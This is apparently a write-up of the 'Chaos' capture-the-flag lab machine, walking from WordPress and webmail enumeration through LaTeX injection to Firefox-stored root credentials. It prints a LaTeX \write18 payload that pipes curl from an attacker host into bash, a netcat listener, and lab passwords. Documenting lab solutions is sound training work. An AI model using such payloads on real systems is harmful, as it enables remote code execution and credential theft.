# Chaos

**Difficulty:** Medium | **OS:** Linux | **IP:** `10.129.93.248`

## Summary
**Chaos** is a medium-difficulty Linux machine that highlights risks associated with exposed content and weak post passphrases, insecure LaTeX document compilation, restricted shell (`rbash`) command allowlists, and credential storage in browser profiles. Initial access is achieved by enumerating virtual hosts and WordPress content to recover webmail credentials (`ayush`), decrypting an intercepted message to find a hidden PDF generator endpoint, and exploiting LaTeX command execution (`\write18`) to trigger a reverse shell. Lateral movement and privilege escalation are completed by escaping a restricted shell for user ayush via allowed utilities (`tar`) and decrypting saved browser credentials (`logins.json`) using the master profile passphrase to obtain `root` access.

## Reconnaissance

### Port Scanning (Nmap)
We begin by enumerating active TCP ports and identifying service versions:

- **80**: HTTP (Apache httpd 2.4.34)
- **110**: POP3 (Dovecot pop3d)
- **143**: IMAP (Dovecot imapd)
- **993**: IMAPS (SSL/TLS IMAP (Dovecot))
- **995**: POP3S (SSL/TLS POP3 (Dovecot))
- **10000**: HTTPS (MiniServ 1.890 (Webmin httpd))

### Virtual Host, Web & Mail Enumeration
1) Enumerating virtual hosts and directories reveals `/wp` and the subdomain wordpress.chaos.htb, alongside a Webmin administrative portal on port `10000`.
2) Inspecting the WordPress site identifies a password-protected post authored by `human`. Testing `human` as the post passphrase unlocks the entry and discloses webmail credentials:
   - Username: ayush
   - Password: jiujitsu
3) Accessing mail via an email client (`claws-mail`) uncovers an encrypted message sent to `sahay` along with key/decryption material. Decrypting the message reveals a hidden endpoint on the main site (`http://chaos.htb/J00_w1ll_f1Nd_n07H1n9_H3r3`)

## Exploitation (Initial Access)

### LaTeX Injection via PDF Generator
The discovered endpoint processes LaTeX input to generate PDF documents.

- **Vulnerability Mechanism:** If the LaTeX compiler runs with shell escape enabled (`--shell-escape`), commands such as `\write18{...}` can invoke operating system utilities during document compilation, leading to remote code execution under the web service context.
- **Execution:**
  1) Host a reverse shell script on an attacker-controlled HTTP server and start a listener (`nc -nlvp 443`).
  2) Submit a LaTeX payload invoking `curl` and piping to `bash`:

  ```
  \immediate\write18{curl http://10.10.14.28/|bash > output}
  ```

  3) Triggering compilation executes the command and establishes an outbound reverse shell session, allowing retrieval of `user.txt`.

## Lateral Movement (ayush) & Privilege Escalation (root)

### Restricted Shell (rbash) Escape
Authenticating as `ayush` using the previously recovered credentials places the session inside a restricted shell (`rbash`) with a limited set of permitted commands. Leveraging an allowed binary such as `tar` with checkpoint/action options provides a standard method to break out of the restricted shell environment into a full interactive shell.

### Browser Profile Credential Recovery
1) Inside `ayush`'s home directory, inspecting `/home/ayush/.mozilla` locates a Firefox profile containing `logins.json` and encrypted credential entries.
2) Transferring the profile directory locally and running a decryption utility (`firefox_decrypt`) with the account password (`jiujitsu`) as the master password decrypts stored credentials:

```
wget -r chaos.htb:8000
./firefox_decrypt.py ../chaos.htb:8000/
```

3) The decrypted output exposes root credentials for Webmin (`https://chaos.htb:10000`) and the system:
   - Username: `root`
   - Password: `Thiv8wrej~`
4) Authenticating as `root` grants full administrative privileges on the system and access to `root.txt`.
